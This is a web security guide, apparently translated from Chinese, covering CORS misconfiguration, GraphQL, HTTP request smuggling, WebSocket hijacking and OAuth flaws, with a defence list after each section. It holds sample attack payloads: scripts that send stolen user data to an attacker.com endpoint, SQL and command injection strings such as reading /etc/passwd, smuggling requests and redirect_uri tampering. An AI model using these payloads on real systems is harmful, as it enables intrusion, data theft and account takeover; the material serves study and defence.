# Modern Web Protocol Security

>**Source**: Derived from the WooYun vulnerability database, OWASP, and industry security practices; it covers the attack surfaces of five major modern web protocols: CORS, GraphQL, HTTP smuggling, WebSocket, and OAuth.
>**Methodology**: WooYun Vulnerability Essence Formula + L1–L4 Systematic Analysis

---

## I. Incorrect CORS Configuration

### 1.1 The Nature of the Vulnerability

```
CORSrisk= Access-Control-Allow-OriginThe configuration is too broad.× Sensitive interfaces lack additional authentication mechanisms.
```

The browser's same-origin policy is intended to serve as a security barrier; however, misconfigured CORS settings can undermine this protection, allowing malicious websites to read users' sensitive data across domains.

### 1.2 Detection Methods

```bash
# Basic testing: Send a custom Origin header to observe the response.
curl -H "Origin: https://evil.com" -I https://target.com/api/userinfo
# Check the response headers:
# Access-Control-Allow-Origin: https://evil.com → Dangerous!
# Access-Control-Allow-Credentials: true → Cookies may be sent in cross-origin requests.
```

**Hazardous Configuration Mode**

| Mode | Risk | Description |
|------|------|------|
| `Access-Control-Allow-Origin: *` | High | Wildcard: any field can be read (but Cookies cannot be included) |
| Dynamic Reflection of Origin | Extremely high | The request Origin is returned directly as a response header |
| `null` Origin allowed | High | `<iframe sandbox>` Null source can be constructed |
| Regular expression matching defect | High | `evil.com.attacker.com` matching `evil.com` |
| Subdomain wildcard | Medium | `*.target.com` Contains subdomains that have lost control |

### 1.3 Modes of Use

```html
<!-- Malicious page: Cross-domain theft of user data-->
<script>
fetch('https://target.com/api/userinfo', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.com/steal?data=' + JSON.stringify(d)));
</script>

<!-- null Originexploitation-->
<iframe sandbox="allow-scripts allow-top-navigation" src="data:text/html,
<script>
fetch('https://target.com/api/userinfo',{credentials:'include'})
.then(r=>r.text()).then(d=>parent.postMessage(d,'*'))
</script>">
</iframe>
```

### 1.4 Defensive Measures

-**Strict whitelist validation of the Origin header**: Do not use dynamic reflection; use an exact-match list.
- Avoid using `Access-Control-Allow-Origin: *` and `Access-Control-Allow-Credentials: true` simultaneously.
- Avoid allowing `null` Origin
- Regular expression matches must be anchored (^ and $) to prevent substring matches from bypassing the intended pattern.
- Sensitive interfaces should incorporate additional authentication measures, such as CSRF tokens, rather than relying solely on CORS.

---

## II. GraphQL Security

### 2.1 The Nature of the Vulnerability

```
GraphQLrisk= Powerful query capabilities × a default open introspection mechanism × lack of fine-grained authorization
```

The GraphQL single endpoint exposes the entire data model; its introspection mechanism provides comprehensive API documentation, so attackers do not need to guess the endpoints.

### 2.2 Internal Query – Information Leakage

```graphql
# Retrieve the complete schema (types, fields, and parameters)
{__schema{types{name,fields{name,args{name,type{name}}}}}}

# Condensed version: Retrieve only the query type.
{__schema{queryType{name,fields{name}}}}

# Retrieve the mutation list
{__schema{mutationType{name,fields{name,args{name}}}}}
```

### 2.3 Common Attack Vectors

**Injection attack**

```graphql
# Parameter concatenation leads to SQL injection.
{ user(name: "admin' OR '1'='1") { id email } }

# NoSQL injection
{ user(filter: "{\"username\": {\"$gt\": \"\"}}") { id email } }
```

**Batch DoS queries (nested queries exhaust resources)**

```graphql
# Deep nesting – exponential database queries
{ user(id:1) { friends { friends { friends { friends { name } } } } } }

# Alias batch query – querying large volumes of data in a single request
{ a: user(id:1){name} b: user(id:2){name} c: user(id:3){name} ... }

# Brute-force attack on batch mutations
mutation { login1: login(user:"admin",pass:"123"){token} login2: login(user:"admin",pass:"456"){token} }
```

B-certification bypassing B

```graphql
# The mutation lacks authentication checks.
mutation { deleteUser(id: 1) { success } }
mutation { updateRole(userId: 1, role: "admin") { success } }
```

### 2.4 Defensive Measures

-**Disable introspection queries in the production environment**: Inspect `__schema`/`__type` requests and reject them.
- Query depth limit (a maximum of 10 levels is recommended) and complexity analysis
- Rate limiting and query timeouts (to prevent batch/nested DoS attacks)
- Field-level permission control (each resolver performs independent authentication)
- Implement parametrized input processing (to prevent injection attacks) and prohibit string concatenation for constructing queries.
- Use persisted queries and allow only pre-registered queries to be executed.

---

## III. HTTP Request smuggling

### 3.1 The Nature of the Vulnerability

```
Front-end proxy(CDN/LB) The parsing of HTTP request boundaries differs from that performed by the backend server.
→ oneTCPConnecting..."smuggle"an additional request was made→ Affects the processing of requests from other users
```

Core contradiction: When `Content-Length` (CL) and `Transfer-Encoding: chunked` (TE) coexist, the frontend and backend select different heads for parsing.

### 3.2 Three Types of Attacks

| Type | Front-end parsing | Back-end parsing | Description |
|------|----------|----------|------|
| CL.TE | Content-Length | Transfer-Encoding | The frontend forwards based on CL; the backend parses based on TE |
| TE.CL | Transfer-Encoding | Content-Length | The frontend forwards based on TE; the backend parses based on CL |
| TE.TE | Transfer-Encoding | Transfer-Encoding | Confusing the TE header causes one party to ignore it |

### 3.3 Classic Payload

**CL.TE smuggling**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

**TE.CL smuggling**

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

**TE.TE confusion variant**

```http
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: identity
Transfer-Encoding:chunked
```

### 3.4 Detection and Utilization

```
test method:
1. Send a CL/TE conflict request and observe any timeout or response anomalies.
2. Send an incomplete request, then observe whether the subsequent requests are affected.
3. Tool: The Burp Suite HTTP Request Smuggler extension

Application scenarios:
- Bypass the front-end WAF/ACL → smuggle malicious requests to the back end
- Hijack other users' requests → steal cookies/session data
- Cache poisoning → Smuggling requests contaminates the CDN cache content.
- Request routing hijacking → redirecting the request to any backend server
```

### 3.5 Defensive Measures

- The frontend and backend should use a unified HTTP parsing library/version.
- The simultaneous presence of CL and TE headers is prohibited; fuzzy requests are rejected.
- Disable HTTP/1.0 Keep-Alive backend connection reuse
- Upgrade to HTTP/2 (binary framing protocol, inherently immune to CL/TE ambiguity)
- Standardize the CDN/LB configuration to process the request headers before forwarding the request.

---

## IV. WebSocket Security

### 4.1 Nature of the Vulnerability

```
WebSocketrisk= HTTPMoving beyond the traditional security model after the handshake phase× The persistent bidirectional channel lacks message-level authentication.
```

Once a WebSocket connection is established, subsequent messages no longer pass through the standard HTTP security mechanisms (such as Cookie SameSite and CSRF tokens).

### 4.2 Cross-Site WebSocket Hijacking (CSWSH)

```html
<!-- Malicious page: hijacks the user's WebSocket connection-->
<script>
var ws = new WebSocket('wss://target.com/ws');
ws.onopen = function() {
    ws.send('{"action":"getPrivateData"}');  // Submit the request in the capacity of a victim
};
ws.onmessage = function(e) {
    // Steal response data
    fetch('https://attacker.com/steal?data=' + encodeURIComponent(e.data));
};
</script>
```

**Principle**: The WebSocket handshake is a standard HTTP request, and the browser automatically includes cookies. If the server does not verify the Origin header, a malicious page can establish an authenticated ws connection.

### 4.3 Message Injection

```javascript
// Sending an injected payload via WebSocket
ws.send('{"query": "admin\' OR 1=1--"}');          // SQL injection
ws.send('{"msg": "<img src=x onerror=alert(1)>"}'); // XSS
ws.send('{"cmd": "ls; cat /etc/passwd"}');           // Command injection
```

### 4.4 Insufficient Authentication

| Issue | Risk | Description |
|------|------|------|
| Authentication occurs only during the handshake | The connection remains valid after the session expires | WS connections can remain active for several hours |
| No message-level authentication | Any connected client can perform all operations | Lack of per-message authorization checks |
| Token transmitted in plaintext | WebSocket not encrypted (ws://) | Use wss:// to enforce encryption |

### 4.5 Defensive Measures

-**Validate the Origin header**: During the handshake, check whether the Origin value is in the whitelist (to prevent CSWSH).
-**Token authentication**: During the handshake, the token is transmitted via URL parameters or in the first message (without relying on cookies).
-**Message validation**: Perform input validation and output encoding (to prevent injection attacks) for each message.
- Use wss:// to enforce encrypted transmission.
- Implement a heartbeat mechanism and automatic disconnection upon Session timeout.
- Message rate limiting (to prevent DoS attacks)

---

## V. OAuth 2.0/OIDC Security

### 5.1 The Nature of the Vulnerability

```
OAuthrisk= Complex multi-party interaction workflows × Loose parameter validation × Implementation deviates from the specifications
```

The OAuth authorization process involves interaction among three parties: the client, the authorization server, and the resource server. Improper configuration at any one of these stages can lead to token leakage or account takeover.

### 5.2 `redirect_uri` Manipulation

```
# Standard procedure
https://auth.target.com/authorize?response_type=code&client_id=app&redirect_uri=https://app.com/callback

# Attack: Tampering with the `redirect_uri` to steal the authorization code
redirect_uri=https://attacker.com/steal           # Complete replacement
redirect_uri=https://app.com.attacker.com/callback # Subdomain confusion
redirect_uri=https://app.com/callback/../../../attacker # Path traversal
redirect_uri=https://app.com/callback?next=https://attacker.com # Open redirection chain
```

### 5.3 Common Attack Vectors

| Attack Type | Principle | Exploitation Conditions |
|----------|------|----------|
| CSRF attack | Missing or predictable `state` parameter | Binding the attacker's account to the victim |
| Token leakage (Referer) | Implicit-mode tokens in URL fragments | Pages containing references to external resources |
| Token leakage (logs) | Authorization codes/tokens are recorded in server logs | Logs are accessible |
| PKCE bypass | The public client does not use `code_challenge` | Simply intercept the authorization code to exchange it for a token |
| IdP Mixing-Up | Mixing-Up the source of authorization responses in multi-IdP scenarios | The client supports multiple OAuth providers |
| Authorization code replay | Authorization code not used in a single transaction | Repeated redemption after the authorization code has been intercepted |

### 5.4 CSRF and the state parameter

```
# Attack process (when the state is missing)
1. The attacker initiates an OAuth authorization request to obtain the authorization code for their own account.
2. Construct the link: https://app.com/callback?code=ATTACKER_CODE
3. Luring the victim to click → The victim's account is linked to the attacker's third-party account.
4. The attacker logs in using a third-party account → takes control of the victim's account.

# Defense: state parameter
state=Random unpredictable value(Bind userSession)
→ During the callback, verify that the `state` matches the Session.
```

### 5.5 Implicit Mode Risk

```
# Implicit Flow – No longer recommended
https://app.com/callback#access_token=eyJ...&token_type=bearer

risk:
- A token in a URL fragment may be leaked via the browser's history or the Referer header.
- The `refresh_token` cannot be used, resulting in a poor user experience.
- Unable to bind the client identity (no client_secret)

→ Alternative approach: Authorization Code Flow + PKCE
```

### 5.6 Defensive Measures

-**Strict redirect_uri whitelist**: exact matching (wildcards/subpaths are not permitted)
-**Mandatory `state` parameter**: binds to the Session, is unpredictable, and is intended for one-time use.
-**Mandatory PKCE**: All clients (especially public clients/SPAs) must use code_challenge.
- Use the Authorization Code Flow and phase out the Implicit Flow.
- The authorization code is for single-use only and has a short validity period (recommended: within 10 minutes).
- Token binding (DPoP/mTLS) prevents tokens from being misused.
- Conduct regular audits of authorized third-party applications and the scope of their permissions.

---

* Extracted from the WooYun vulnerability database (88,636 entries) + OWASP/RFC security standards | For security research and defensive reference only*
